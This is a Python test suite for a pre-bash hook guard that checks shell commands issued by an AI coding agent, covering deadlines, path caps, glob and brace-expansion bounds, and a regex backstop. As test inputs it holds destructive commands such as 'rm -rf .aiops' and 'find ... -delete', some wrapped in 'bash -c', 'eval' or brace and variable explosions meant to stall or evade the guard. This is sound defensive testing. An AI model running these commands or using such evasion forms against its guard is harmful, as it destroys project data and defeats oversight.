            self.assertIs(signal.getsignal(signal.SIGALRM), mine)
        finally:
            signal.setitimer(signal.ITIMER_REAL, 0)
            signal.signal(signal.SIGALRM, before)
        self.assertEqual(fired, [])

    def test_off_the_main_thread(self):
        import threading

        from sdlc_engine import guards

        self.to_execution()
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        main = guards.check_bash(self.hook_input("Bash", command="rm -rf .aiops"))
        got = []
        payload = self.hook_input("Bash", command="rm -rf .aiops")
        t = threading.Thread(target=lambda: got.append(guards.check_bash(payload)))
        t.start()
        t.join(30)
        self.assertEqual(got, [main])

    def test_cli_backstop(self):
        """The backstop ends the process during one C call that holds the GIL (a catastrophic regex), which neither
        SIGALRM nor a Python thread can interrupt; exit 1, which engine.sh reads as G-FAIL-04 (0025 S16)."""
        code = (
            "import re, sys; sys.path.insert(0, sys.argv[1]); from sdlc_engine import cli\n"
            "cli._arm_backstop(0.5)\n"
            "re.match(r'(a|a)*b', 'a' * 60)\n"
        )
        import time

        t = time.monotonic()
        r = self.child("backstop", code=code)
        self.assertIsNotNone(r, "the backstop never fired")
        self.assertLess(time.monotonic() - t, 10)
        self.assertEqual(r.returncode, 1, r.stderr[-500:])
        self.assertIn("Timeout", r.stderr)
        code = (
            "import sys, time; sys.path.insert(0, sys.argv[1]); from sdlc_engine import cli\n"
            "b = cli._arm_backstop(0.5); b.cancel(); time.sleep(1.5); print('alive')\n"
        )
        r = self.child("cancelled", code=code)
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "alive"), r.stderr[-500:])


class PathCap(RepoCase):
    """0025 S13 (review round 2, HIGH): the gate guard refuses a path over 4,096 bytes (PATH_MAX: the OS refuses it
    with ENAMETOOLONG) before it resolves it, in every resolution of `guards.py`, so no path's resolution can hold
    pre-bash past the hook timeout; a path at the cap is decided as before."""

    LONG = PatchBound.B
    FORMS = ("rm -rf $b", "echo x > $b/f", "cp f $b", "mkdir -p $b", "find $b -name x -delete")

    def decide_guarded(self, cmd):
        """check_bash with realpath and resolve failing the test if they ever see a path over 4,096 bytes."""
        from pathlib import Path
        from unittest import mock

        from sdlc_engine import guards

        real_rp, real_res = os.path.realpath, Path.resolve

        def rp(p, *a, **kw):
            assert len(os.fsencode(p)) <= 4096, "realpath on a path over 4,096 bytes"
            return real_rp(p, *a, **kw)

        def res(self_, *a, **kw):
            assert len(os.fsencode(str(self_))) <= 4096, "resolve on a path over 4,096 bytes"
            return real_res(self_, *a, **kw)

        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        with mock.patch("os.path.realpath", rp), mock.patch.object(Path, "resolve", res):
            return guards.check_bash(self.hook_input("Bash", command=cmd)) or ""

    def test_long_path_blocks_before_resolving_initialized(self):
        self.to_execution()
        for form in self.FORMS:
            with self.subTest(form=form):
                said = self.decide_guarded(f"{self.LONG}; {form}")
                self.assertIn("[G-FAIL-03]", said)
                self.assertIn("4,096 bytes per path", said)

    def test_long_path_never_resolved_uninitialized(self):
        import shutil

        shutil.rmtree(self.root / ".aiops")
        for form in self.FORMS:  # the safety checks resolve some of these: a block, never a long resolution
            with self.subTest(form=form):
                said = self.decide_guarded(f"{self.LONG}; {form}")
                self.assertNotRegex(said, r"\[G-(?!FAIL-03)")

    def test_paths_at_the_cap_unchanged(self):
        self.to_execution()
        n = 4095 - len(os.fsencode(str(self.root))) - 1  # the path joined to the cwd; PATH_MAX counts the NUL
        at = ("x/" * n)[: n - 1] + "y"
        self.assertEqual(len(os.fsencode(str(self.root / at))), 4095)
        self.assertEqual(self.decide_guarded(f"rm -rf {at}"), "")
        self.assertIn("[G-FAIL-03]", self.decide_guarded(f"rm -rf {at}x"))


class _ClockedScandir:
    """os.scandir that moves a fake clock `step` seconds per entry it yields (0025 S3)."""

    def __init__(self, real, now, step):
        self.real, self.now, self.step = real, now, step

    def __call__(self, path="."):
        clock = self

        class It:
            def __init__(self):
                self.it = clock.real(path)

            def __enter__(self):
                return self

            def __exit__(self, *a):
                self.it.close()

            def __iter__(self):
                for e in self.it:
                    clock.now[0] += clock.step
                    yield e

            def close(self):
                self.it.close()

        return It()


class ExpansionBound(RepoCase):
    """0025 S3 (R-1, AC-1): `engine.sh pre-bash` expands a write or delete target on the bounded walker (1,024
    directory entries per glob), under one 5 s deadline per call shared by its nested readings (`bash -c`, `eval`),
    in name order, with or without `.aiops/`: past a bound it blocks with G-FAIL-03 naming the glob."""

    FORMS = (
        ("rm -rf big/*/x; rm -rf .aiops", "big/*/x"),
        ("d=big; rm $d/*/x", "big/*/x"),
        ("rm {big,x}/*/x", "{big,x}/*/x"),
        ("bash -c 'rm big/*/x'", "big/*/x"),
        ("eval 'rm big/*/x'", "big/*/x"),
        ("cp -tbig/*/x f", "big/*/x"),
        ("mkdir big/*/x", "big/*/x"),
        ("echo x > big/*/x", "big/*/x"),
    )

    def setUp(self):
        super().setUp()
        for i in range(1100):
            (self.root / "big" / f"d{i:04}").mkdir(parents=True)
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)

    def decide(self, cmd):
        from sdlc_engine import guards

        return guards.check_bash(self.hook_input("Bash", command=cmd)) or ""

    def huge_glob_blocks(self):
        for cmd, word in self.FORMS:
            with self.subTest(cmd=cmd):
                said = self.decide(cmd)
                self.assertIn("[G-FAIL-03]", said)
                self.assertIn(f"'{word}'", said)
                self.assertIn("1,024 directory entries", said)
                self.assertIn("narrow the glob", said)

    def test_huge_glob_blocks_initialized(self):
        self.to_execution()
        self.huge_glob_blocks()

    def test_huge_glob_blocks_uninitialized(self):
        import shutil

        shutil.rmtree(self.root / ".aiops")
        self.huge_glob_blocks()

    def test_deadline_is_shared(self):
        from unittest import mock

        from helpers import LockWork

        self.to_execution()
        for top, n in (("a", 100), ("b", 500)):  # 1 s and 5 s per walk at 0.01 s per entry
            for i in range(n):
                (self.root / top / f"d{i:03}").mkdir(parents=True)
        now, stack = LockWork.fake_clock()
        with stack, mock.patch("os.scandir", _ClockedScandir(os.scandir, now, 0.01)):
            alone = self.decide("rm a/*/x")
            now[0] = 0.0
            said = self.decide("rm a/*/x; bash -c 'rm b/*/x'")
        self.assertNotIn("[G-FAIL-03]", alone)  # however often the engine walks a/, alone it stays under 5 s
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("'b/*/x'", said)
        self.assertIn("after 5 s", said)

    def test_deadline_is_reset(self):
        from sdlc_engine import guards

        self.to_execution()
        self.assertIn("[G-FAIL-03]", self.decide("rm big/*/x"))
        self.assertIsNone(guards._DEADLINE.get())
        self.assertEqual(self.decide("ls"), "")
        self.assertIsNone(guards._DEADLINE.get())

    def test_expansion_in_name_order(self):
        from unittest import mock

        from sdlc_engine import guards

        d = self.root / "d"
        for name in ("c", "b", "a"):
            (d / name).mkdir(parents=True)
        real = os.scandir

        class Reversed:
            def __init__(self, path="."):
                with real(path) as it:
                    self.entries = sorted(it, key=lambda e: e.name, reverse=True)

            def __enter__(self):
                return iter(self.entries)

            def __exit__(self, *a):
                return False

            def __iter__(self):
                return iter(self.entries)

        with mock.patch("os.scandir", Reversed):
            got = guards._expand("d/*", str(self.root))
        self.assertEqual(got, [str(d / n) for n in ("a", "b", "c")])

    # 0025 S10 (review round 1, HIGH): a brace list multiplies its alternatives with no glob at all, so the walker's
    # bound never applied: `{a,b}` × 20 (about 110 bytes) held pre-bash for hours, past the hook timeout.
    BRACES = (
        ("echo x > " + "{a,b}" * 20 + "; rm -rf .aiops", "{a,b}{a,b}"),
        ("rm -rf " + "{a,b,c,d,e,f,g,h,i,j}" * 6 + "; rm -rf .aiops", "{a,b,c,d,e,f,g,h,i,j}"),
        ("d={a,b}; d=$d$d; d=$d$d; d=$d$d; d=$d$d; d=$d$d; rm -rf $d; rm -rf .aiops", "{a,b}{a,b}"),
    )

    def decide_child(self, cmd, timeout=30):
        """(decision, CPU seconds) of check_bash in a child, or None if it still ran after `timeout` (killed)."""
        import json
        import subprocess
        import sys

        code = (
            "import json, sys, time; sys.path.insert(0, sys.argv[1]); from sdlc_engine import guards; "
            "t = time.process_time(); said = guards.check_bash(json.loads(sys.argv[2])) or ''; "
            "print(json.dumps([said, time.process_time() - t]))"
        )
        payload = json.dumps(self.hook_input("Bash", command=cmd))
        try:
            r = subprocess.run(
                [sys.executable, "-c", code, str(ROOT / "lib"), payload],
                capture_output=True, text=True, timeout=timeout, cwd=self.root,
            )  # fmt: skip
        except subprocess.TimeoutExpired:
            return None
        self.assertEqual(r.returncode, 0, r.stderr)
        return json.loads(r.stdout)

    def brace_explosion_blocks(self):
        for cmd, word in self.BRACES:
            with self.subTest(cmd=cmd[:60]):
                got = self.decide_child(cmd)
                self.assertIsNotNone(got, f"pre-bash still ran after 30 s: {cmd[:60]}")
                self.assertIn("[G-FAIL-03]", got[0])
                self.assertIn(f"'{word}", got[0])
                self.assertIn("1,024 brace alternatives", got[0])
        ten = self.decide_child("echo x > " + "{a,b}" * 10)  # 1,024 alternatives: at the cap, allowed
        twenty = self.decide_child("echo x > " + "{a,b}" * 20)
        self.assertNotIn("brace alternatives", ten[0])  # at the cap; its 1,024 targets may still meet the deadline
        self.assertLessEqual(twenty[1], 3 * max(ten[1], 0.05), "the cost grows with the groups past the cap")

    def test_brace_explosion_blocks_initialized(self):
        self.to_execution()
        self.brace_explosion_blocks()

    def test_brace_explosion_blocks_uninitialized(self):
        import shutil

        shutil.rmtree(self.root / ".aiops")
        self.brace_explosion_blocks()

    def test_braces_under_the_cap_unchanged(self):
        import json

        from protected_oracle import old_braces
        from sdlc_engine import guards

        words = {"a.{txt,md}", "src/{a,b}/{c,d}", "{a,{b,c}}", "{a,a}{b,b}", "x{,y}", "${x}{a,b}", "{a,b}" * 10,
                 "{x}", "a{b,c}d{e,f}g", "{,}", "pre/{1,2,3}/{4,5}/post"}  # fmt: skip
        for e in json.loads((ROOT / "tests" / "fixtures" / "guard-corpus.json").read_text()):
            payload = e.get("payload")
            ti = payload.get("tool_input") if isinstance(payload, dict) else None
            cmd = ti.get("command") if isinstance(ti, dict) else None
            if not isinstance(cmd, str):
                continue
            words.update(w for w in cmd.split() if "{" in w and "," in w)
        self.assertGreater(len(words), 11)
        for w in sorted(words):
            with self.subTest(word=w):
                self.assertEqual(guards._braces(w), old_braces(w))

    def test_substituted_word_cap(self):
        self.to_execution()
        said = self.decide("d=x" + "; d=$d$d" * 20 + "; rm -rf $d")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("65,536 bytes", said)

    def test_find_filters_read_the_deadline(self):
        """0025 S14 (review round 2, MEDIUM): a filtered `find` matches every test against every `.aiops` entry; the
        loop reads the deadline per entry, and more than 1,024 tests block."""

        from helpers import LockWork
        from sdlc_engine import guards

        self.to_execution()
        real = guards._fnmatch

        def slow(*a, **kw):
            now[0] += 0.1
            return real(*a, **kw)

        now, stack = LockWork.fake_clock()
        tests = " ".join(f"-iname x{i}" for i in range(60))
        protected = patch_guards("_find_hits_protected", return_value=None)  # 0025 S16: only .aiops's
        with stack, protected, patch_guards("_fnmatch", slow):
            said = self.decide(f"find . {tests} -delete")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("'.aiops' after 5 s", said)
        said = self.decide("find . " + " ".join(f"-name x{i}" for i in range(1025)) + " -delete")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("1,024 find tests", said)

    def test_substituted_total_cap(self):
        """0025 S14 (review round 2): the substituted bytes of one segment are capped in total, counted in bytes."""
        self.to_execution()
        b = "b=é" + "; b=$b$b" * 14  # 16,384 characters, 32,768 bytes
        said = self.decide(f"{b}; echo $b $b $b")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("65,536 bytes of substituted variables", said)
        self.assertEqual(self.decide(f"{b}; echo $b"), "")

    def test_cd_chain_is_bounded(self):
        """0025 S16 (review round 3, HIGH): a `cd` chain is bounded in length (a cwd of 4,096 bytes or more blocks
        before it is joined), in time (the deadline at the top of every segment) and in substituted bytes per call
        (1 MiB across segments and nested readings, besides each segment's 65,536)."""

        from helpers import LockWork
        from sdlc_engine import guards

        self.to_execution()
        b = "b=a/" + "; b=$b$b" * 9  # 1,024 bytes
        said = self.decide(f"{b}; " + "cd $b; " * 5 + "true")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("4,096 bytes per path", said)
        self.assertEqual(self.decide(f"{b}; cd $b; cd $b; true"), "")
        real, segs = guards._strip_prefix, []

        def slow(*a, **kw):
            segs.append(1)
            now[0] += 1.0
            return real(*a, **kw)

        now, stack = LockWork.fake_clock()
        with stack, patch_guards("_strip_prefix", slow):
            said = self.decide("cd x; " * 50 + "true")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("after 5 s", said)
        self.assertLessEqual(len(segs), 10, "the chain ran past the deadline")
        big = "b=é" + "; b=$b$b" * 14  # 32,768 bytes
        said = self.decide(f"{big}; " + "echo $b; " * 40 + "true")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("1 MiB of substituted variables per call", said)
        # 0026 S44: the quoted `;` adds the plain reading, which draws on the same 1 MiB per call, so the form under
        # the cap is half as long as before (32 KiB x 11 a reading); 20 echoes now block (stricter, fail-closed)
        said = self.decide(f"{big}; " + "bash -c 'echo $b; " * 1 + "'; " + "echo $b; " * 10 + "true")
        self.assertEqual(said, "")
        said = self.decide(f"{big}; " + "bash -c 'echo $b; " * 1 + "'; " + "echo $b; " * 20 + "true")
        self.assertIn("1 MiB of substituted variables per call", said)

    def test_dir_rels_pass_reads_the_deadline(self):
        """0025 S14 (review round 2): the `dir_rels` pass reads the deadline per judged target."""

        from helpers import LockWork
        from sdlc_engine import guards

        self.to_execution()
        for i in range(50):
            (self.root / "many" / f"d{i:02}").mkdir(parents=True)
        real, calls = guards._dir_rel, []

        def slow(*a, **kw):
            calls.append(a)
            now[0] += 1.0
            return real(*a, **kw)

        now, stack = LockWork.fake_clock()
        with stack, patch_guards("_dir_rel", slow):
            said = self.decide("rm -rf many/d*")
        self.assertIn("[G-FAIL-03]", said)
        self.assertLessEqual(len(calls), 7, "the pass ran past the deadline")

    def test_brace_group_counted_first(self):
        """0025 S14 (review round 2): a group's alternatives are counted before any is built, so a long word with
        many commas blocks without allocating them."""
        import tracemalloc

        from sdlc_engine.core import errors as _e
        from sdlc_engine import guards

        word = "a" * 30000 + "{" + "," * 1100 + "}"
        tracemalloc.start()
        try:
            with self.assertRaises(_e.ScanBounded) as e:
                guards._braces(word)
            peak = tracemalloc.get_traced_memory()[1]
        finally:
            tracemalloc.stop()
        self.assertEqual(e.exception.limit, "1,024 brace alternatives")
        self.assertLess(peak, 4 * 1024 * 1024, "the alternatives were built before they were counted")

    def test_per_target_loops_read_the_deadline(self):

        from helpers import LockWork
        from sdlc_engine import guards

        self.to_execution()
        (self.root / "many").mkdir()
        for i in range(1000):
            (self.root / "many" / f"f{i:04}").write_text("")
        real = guards._expand

        def then_late(target, cwd):  # the walk itself ends in time; the clock passes the deadline right after
            out = real(target, cwd)
            now[0] = 100.0
            return out

        for cmd in ("rm many/f*", "touch many/f*"):
            with self.subTest(cmd=cmd):
                now, stack = LockWork.fake_clock()
                with stack, patch_guards("_expand", then_late):
                    said = self.decide(cmd)
                self.assertIn("[G-FAIL-03]", said)
                self.assertIn("after 5 s", said)


if __name__ == "__main__":
    unittest.main()
